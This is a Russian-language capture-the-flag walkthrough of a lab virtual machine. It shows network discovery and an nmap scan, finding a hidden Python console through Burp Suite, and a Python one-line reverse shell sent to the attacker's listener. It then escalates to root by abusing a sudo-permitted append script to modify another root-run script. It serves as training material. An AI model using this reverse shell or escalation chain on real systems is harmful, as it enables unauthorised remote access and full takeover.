Цель - Найти флаг, получить права доступа пользователя root(сложность: Medium)

Решение:

1.Найдём IP адрес жертвы:
```bash
  sudo netdiscover -r 10.0.2.0/24
```
10.0.2.19

2.Сканируем порты жертвы:
```bash
  nmap -sS -sC -sV -v -p- 10.0.2.19 -oN PhantomCTF_nmap
```
```bash
  Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-05 10:01 -0400
  NSE: Loaded 158 scripts for scanning.
  NSE: Script Pre-scanning.
  Initiating NSE at 10:01
  Completed NSE at 10:01, 0.00s elapsed
  Initiating NSE at 10:01
  Completed NSE at 10:01, 0.00s elapsed
  Initiating NSE at 10:01
  Completed NSE at 10:01, 0.00s elapsed
  Initiating ARP Ping Scan at 10:01
  Scanning 10.0.2.19 [1 port]
  Completed ARP Ping Scan at 10:01, 0.03s elapsed (1 total hosts)
  Initiating Parallel DNS resolution of 1 host. at 10:01
  Completed Parallel DNS resolution of 1 host. at 10:01, 2.02s elapsed
  Initiating SYN Stealth Scan at 10:01
  Scanning 10.0.2.19 [65535 ports]
  Discovered open port 22/tcp on 10.0.2.19
  Discovered open port 5000/tcp on 10.0.2.19
  Discovered open port 5144/tcp on 10.0.2.19
  Completed SYN Stealth Scan at 10:01, 8.48s elapsed (65535 total ports)
  Initiating Service scan at 10:01
  Scanning 3 services on 10.0.2.19
  Completed Service scan at 10:01, 6.04s elapsed (3 services on 1 host)
  NSE: Script scanning 10.0.2.19.
  Initiating NSE at 10:01
  Completed NSE at 10:01, 0.27s elapsed
  Initiating NSE at 10:01
  Completed NSE at 10:01, 0.02s elapsed
  Initiating NSE at 10:01
  Completed NSE at 10:01, 0.00s elapsed
  Nmap scan report for 10.0.2.19
  Host is up (0.00021s latency).
  Not shown: 65532 closed tcp ports (reset)
  PORT     STATE SERVICE VERSION
  22/tcp   open  ssh     OpenSSH 7.6p1 Ubuntu 4 (Ubuntu Linux; protocol 2.0)
  | ssh-hostkey: 
  |   2048 a0:06:24:c5:77:01:ef:f8:f0:35:57:d3:d1:c9:a5:2e (RSA)
  |   256 01:8a:4d:bc:1b:14:f1:ee:a1:b9:20:27:94:8c:ad:a2 (ECDSA)
  |_  256 dd:10:da:fb:56:4e:37:24:40:2a:3e:23:a1:fb:58:48 (ED25519)
  5000/tcp open  http    Werkzeug httpd 2.0.3 (Python 3.6.9)
  |_http-title: Cyberpunk Home
  |_http-server-header: Werkzeug/2.0.3 Python/3.6.9
  | http-methods: 
  |_  Supported Methods: GET HEAD OPTIONS
  5144/tcp open  http    Werkzeug httpd 2.0.3 (Python 3.6.9)
  |_http-server-header: Werkzeug/2.0.3 Python/3.6.9
  |_http-title: 404 Not Found
  MAC Address: 08:00:27:D5:56:F5 (Oracle VirtualBox virtual NIC)
  Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
  
  NSE: Script Post-scanning.
  Initiating NSE at 10:01
  Completed NSE at 10:01, 0.00s elapsed
  Initiating NSE at 10:01
  Completed NSE at 10:01, 0.00s elapsed
  Initiating NSE at 10:01
  Completed NSE at 10:01, 0.00s elapsed
  Read data files from: /usr/share/nmap
  Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
  Nmap done: 1 IP address (1 host up) scanned in 17.23 seconds
             Raw packets sent: 65536 (2.884MB) | Rcvd: 65536 (2.621MB)
```

3.Перейдём на все найденные http и вкладки этого адреса:
http://10.0.2.19:5000/
![Uploading image.png…]()
http://10.0.2.19:5000/status
![Uploading image.png…]()
http://10.0.2.19:5144/
![Uploading image.png…]()

4.Заметим что на http://10.0.2.19:5000/status какая то нестандартная стилистика ошибки. Попробуем проанализировать этот поддомен с помощью BurpSuite:
![Uploading image.png…]()
Попробуем поменять запрос с GET на POST и отправим его:
![Uploading image.png…]()
Отлично! Нашли скрытую директорию http, тем более на порту 5144. Посмотрим что там:
![Uploading image.png…]()
Мы нашли терминал для исполнения python команд

5.Вставим туда однострочный rev shell и активируем его, включив при этом на своей атакующей машине слушатель портов ```bash nc -lvnp 9001```:
```bash
  import socket,subprocess,os;MY_IP="10.0.2.15";PORT=9001;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((MY_IP,PORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])
```
После этого мы получаем доступ к терминалу этой системы на своей атакующей машине. После этого делаем вид TTY этого терминала с помощью того же питона:
```bash
  nc -lvnp 9001
  listening on [any] 9001 ...
  connect to [10.0.2.15] from (UNKNOWN) [10.0.2.19] 41844
  /bin/sh: 0: can't access tty; job control turned off
  $ python3 -c 'import pty; pty.spawn("/bin/bash")'
  www-data@ctf:/var/myflask$
```

6.Посмотрим, какие команды можно использовать с помощью sudo но без использовании пароля:
```bash
  www-data@ctf:/var/myflask$ sudo -l
```
```bash
  Matching Defaults entries for www-data on ctf:
      env_reset, mail_badpass,
      secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin
  
  User www-data may run the following commands on ctf:
      (jesse) NOPASSWD: /bin/bash
```
Попробуем исполнить /bin/bash от пользователя jesse:
```bash
  www-data@ctf:/var/myflask$ sudo -u jesse /bin/bash
```
Теперь проверим, какие есть команды которые можно использовать без пароля sudo:
```bash
  jesse@ctf:/var/myflask$ sudo -l
  sudo -l
  Matching Defaults entries for jesse on ctf:
      env_reset, mail_badpass,
      secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin
  
  User jesse may run the following commands on ctf:
      (ALL) NOPASSWD: /usr/local/bin/print_hello.sh
      (ALL) NOPASSWD: /usr/local/bin/append_to_file.sh
```
Ага. Есть какие то исполняемые файлы, исполняемые от прав root. Посмотрим, что это за файлы:
```bash
  jesse@ctf:/var/myflask$ cat /usr/local/bin/print_hello.sh
  cat /usr/local/bin/print_hello.sh
  #!/bin/bash
  echo "Hello, root"
```
Просто исполняемый файл
```bash
  jesse@ctf:/var/myflask$cat /usr/local/bin/append_to_file.sh
  #!/bin/bash
  
  if [ "$#" -ne 2 ]; then
      echo "Usage: append_to_file.sh <filename> <string>"
      exit 1
  fi
  
  FILENAME=$1
  STRING=$2
  
  echo "$STRING" >> "$FILENAME"
```
А вот этот скрипт, как мы можем проанализировать, добавляет написанную строку в выбранный вами файл. Используем это, чтобы записать нужную для получения rootа команду:
```bash
  jesse@ctf:/var/myflask$ sudo /usr/local/bin/append_to_file.sh /usr/local/bin/print_hello.sh /bin/bash
<_to_file.sh /usr/local/bin/print_hello.sh /bin/bash
jesse@ctf:/var/myflask$ sudo /usr/local/bin/print_hello.sh
sudo /usr/local/bin/print_hello.sh
Hello, root
root@ctf:/var/myflask# whoami
whoami
root
root@ctf:/var/myflask# cd /
cd /
root@ctf:/# cd root
cd root
root@ctf:/root# ls -la
ls -la
total 40
drwx------  5 root root 4096 Aug 10  2024 .
drwxr-xr-x 23 root root 4096 Aug 10  2024 ..
-rw-------  1 root root 1924 Aug 10  2024 .bash_history
-rw-r--r--  1 root root 3106 Apr  9  2018 .bashrc
drwx------  3 root root 4096 Aug 10  2024 .cache
drwxr-xr-x  3 root root 4096 Aug 10  2024 .local
-rw-r--r--  1 root root  148 Aug 17  2015 .profile
-rw-------  1 root root   19 Aug 10  2024 .python_history
-rw-r--r--  1 root root  273 Aug 10  2024 root.txt
drwx------  2 root root 4096 Aug 10  2024 .ssh
root@ctf:/root# cat root.txt
cat root.txt
     .-.
   .'   `.
   :g g   :
   : o    `.
  :         ``.
 :             `.
:  :         .   `.
:   :          ` . `.
 `.. :            `. ``;
    `:;             `:'
       :              `.
        `.              `.     .
          `'`'`'`---..,___`;.-'
        CTF{C00l}
```
Вот получен root и найден флаг)
